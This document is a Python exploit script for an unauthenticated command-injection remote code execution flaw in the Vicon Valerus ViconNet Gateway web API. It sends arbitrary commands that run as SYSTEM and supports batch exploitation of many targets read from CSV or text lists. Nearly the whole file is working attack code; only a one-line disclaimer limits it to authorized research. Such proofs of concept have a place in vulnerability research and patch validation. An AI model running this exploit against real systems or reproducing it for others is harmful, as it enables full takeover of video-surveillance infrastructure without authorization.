#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
VULN-001 - Vicon Valerus ViconNet Gateway unauthenticated command injection RCE exploit

Vulnerability overview:
    The Vicon Valerus ViconNet Gateway 25.200.46.0 Web API endpoint
    POST /NVR/api/v1/upgrades/multiformat-file-Execute/start receives a [FromBody] string cmd,
    concatenates it directly after cmd.exe /c and executes it via Process.Start, with no
    authentication, no authorization flag gate, and no input validation.
    The service runs as LocalSystem, so unauthenticated reachability yields nt authority\\system RCE.

Authentication requirements:
    None (unauthenticated). The request needs no cookie / token / Authorization header.

Usage examples:
    python3 vicon_valerus_unauth_cmd_injection_rce.py <target> <port> "<cmd>"
    python3 vicon_valerus_unauth_cmd_injection_rce.py 127.0.0.1 8084 "whoami > vicon_whoami.txt"
    python3 vicon_valerus_unauth_cmd_injection_rce.py 127.0.0.1 8084 "hostname > vicon_host.txt"
    python3 vicon_valerus_unauth_cmd_injection_rce.py 127.0.0.1 8084 "ipconfig > vicon_ip.txt"

Default parameters:
    With no arguments, prints usage. target defaults to 127.0.0.1, port defaults to 8084.

Pure standard library declaration:
    Uses only the Python standard library (urllib / json / sys / ssl), no third-party deps (e.g. requests).

Sink note:
    ExecuteCommand splits the command on \\ and / to quote arguments, so commands containing
    Windows path backslashes (e.g. C:\\Windows\\Temp\\x.txt) get corrupted. Prefer relative paths
    (relative to the service CWD C:\\Program Files\\Vicon\\ViconNetGateway\\) or backslash-free commands.

For authorized security research only.
"""

import sys
import json
import ssl
import argparse
import csv
import pathlib
import socket
import urllib.request
import urllib.error
from concurrent.futures import ThreadPoolExecutor


def exploit(target: str, port: int, cmd: str, use_https: bool = False) -> dict:
    """
    Send the unauthenticated command injection request.

    Returns:
        dict with keys: status, body, error
    """
    scheme = "https" if use_https else "http"
    url = "{scheme}://{target}:{port}/NVR/api/v1/upgrades/multiformat-file-Execute/start".format(
        scheme=scheme, target=target, port=port
    )

    # [FromBody] string cmd requires application/json + a JSON string body.
    # json.dumps correctly escapes " and \, and preserves > literally (the redirect character).
    payload = json.dumps(cmd)

    req = urllib.request.Request(
        url,
        data=payload.encode("utf-8"),
        method="POST",
        headers={"Content-Type": "application/json"},
    )

    result = {"status": None, "body": "", "error": None, "url": url, "payload": payload}

    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE

    try:
        with urllib.request.urlopen(req, timeout=15, context=ctx if use_https else None) as resp:
            result["status"] = resp.getcode()
            result["body"] = resp.read().decode("utf-8", errors="replace")
    except urllib.error.HTTPError as e:
        result["status"] = e.code
        result["body"] = e.read().decode("utf-8", errors="replace")
        result["error"] = "HTTPError {}".format(e.code)
    except urllib.error.URLError as e:
        result["error"] = "URLError: {}".format(e.reason)
    except Exception as e:
        result["error"] = "{}: {}".format(type(e).__name__, e)

    return result


def check_target(target: str, port: int, timeout: float = 5.0) -> bool:
    """Non-destructive check: TCP reachability + API root responds (no command)."""
    try:
        with socket.create_connection((target, port), timeout=timeout):
            pass
    except OSError as exc:
        print(f"[-] {target}:{port} unreachable ({exc})")
        return False
    try:
        scheme = "https" if port == 8444 else "http"
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        req = urllib.request.Request(f"{scheme}://{target}:{port}/NVR/api/v1/", method="GET")
        with urllib.request.urlopen(req, timeout=timeout, context=ctx) as resp:
            status = resp.getcode()
        print(f"[+] {target}:{port} API root reachable (HTTP {status})")
        return True
    except Exception as exc:  # noqa: BLE001
        print(f"[?] {target}:{port} port open but API probe failed: {exc}")
        return True


def run_parallel(items, worker, threads):
    if threads <= 1 or len(items) <= 1:
        return [worker(i) for i in items]
    with ThreadPoolExecutor(max_workers=threads) as executor:
        return list(executor.map(worker, items))


def main():
    parser = argparse.ArgumentParser(
        description="Vicon Valerus ViconNet Gateway unauth command-injection RCE")
    parser.add_argument("mode", nargs="?", choices=["check", "exploit"], default=None,
                        help="mode: check (non-destructive) or exploit (default)")
    parser.add_argument("target_or_file", nargs="?",
                        help="target host/IP or CSV/txt file (batch, auto-detected)")
    parser.add_argument("port", nargs="?", type=int, default=8084, help="port (default 8084)")
    parser.add_argument("cmd", nargs="?", default="whoami > vicon_whoami.txt",
                        help="command to execute (default: whoami > vicon_whoami.txt)")
    parser.add_argument("--check", action="store_true",
                        help="non-destructive check: TCP + API root probe, no command")
    parser.add_argument("--input", default="",
                        help="CSV or one-per-line target list (host[,port])")
    parser.add_argument("-o", "--output", default="", help="write JSON results to this file")
    parser.add_argument("--threads", type=int, default=4, help="concurrent targets (default 4)")
    args = parser.parse_args()
    if args.mode == "check":
        args.check = True
    if args.target_or_file and not args.input:
        if pathlib.Path(args.target_or_file).is_file():
            args.input = args.target_or_file
        else:
            args.target = args.target_or_file

    targets = [(args.target, args.port)] if getattr(args, "target", None) else []
    if args.input:
        p = pathlib.Path(args.input)
        targets = []
        if p.suffix.lower() == ".csv":
            with open(p, newline="", encoding="utf-8") as fh:
                for row in csv.DictReader(fh):
                    host = (row.get("host") or row.get("target") or row.get("url") or "").strip()
                    if not host:
                        continue
                    port = int(row["port"]) if row.get("port") else 8084
                    targets.append((host, port))
        else:
            for line in p.read_text(encoding="utf-8", errors="replace").splitlines():
                line = line.strip()
                if not line or line.startswith("#"):
                    continue
                parts = line.split()
                host = parts[0]
                port = int(parts[1]) if len(parts) > 1 else 8084
                targets.append((host, port))

    if not targets:
        parser.print_help()
        return 1

    def worker(item):
        target, port = item
        if args.check:
            r = check_target(target, port)
            return {"target": target, "port": port, "check": bool(r)}
        print("[*] VULN-001 Vicon Valerus unauthenticated command injection RCE")
        print(f"[*] target : {target}:{port} (http)")
        print("[*] endpoint: /NVR/api/v1/upgrades/multiformat-file-Execute/start")
        print(f"[*] command: {args.cmd}")
        res = exploit(target, port, args.cmd, use_https=False)
        print(f"[*] URL    : {res['url']}")
        print(f"[+] HTTP status: {res['status']}")
        print(f"[*] response body: {res['body']!r}")
        if res["error"]:
            print(f"[!] error: {res['error']}")
            return {"target": target, "port": port, "status": res["status"], "success": False}
        if res["status"] == 200:
            print("[+] 200 OK - command dispatched to cmd.exe /c (async Task.Run)")
            return {"target": target, "port": port, "status": res["status"], "success": True}
        else:
            print("[!] non-200 response, command may not have executed")
            return {"target": target, "port": port, "status": res["status"], "success": False}
    results = run_parallel(targets, worker, args.threads)
    ok = sum(1 for x in results if x.get("check", x.get("success", False)))
    print(f"[*] done: {ok}/{len(targets)} targets succeeded")
    if args.output:
        with open(args.output, "w", encoding="utf-8") as fh:
            json.dump(results, fh, indent=2, ensure_ascii=False)
        print(f"[+] results written to {args.output}")
    return 0 if ok else (1 if targets and not args.check else 0)


if __name__ == "__main__":
    main()
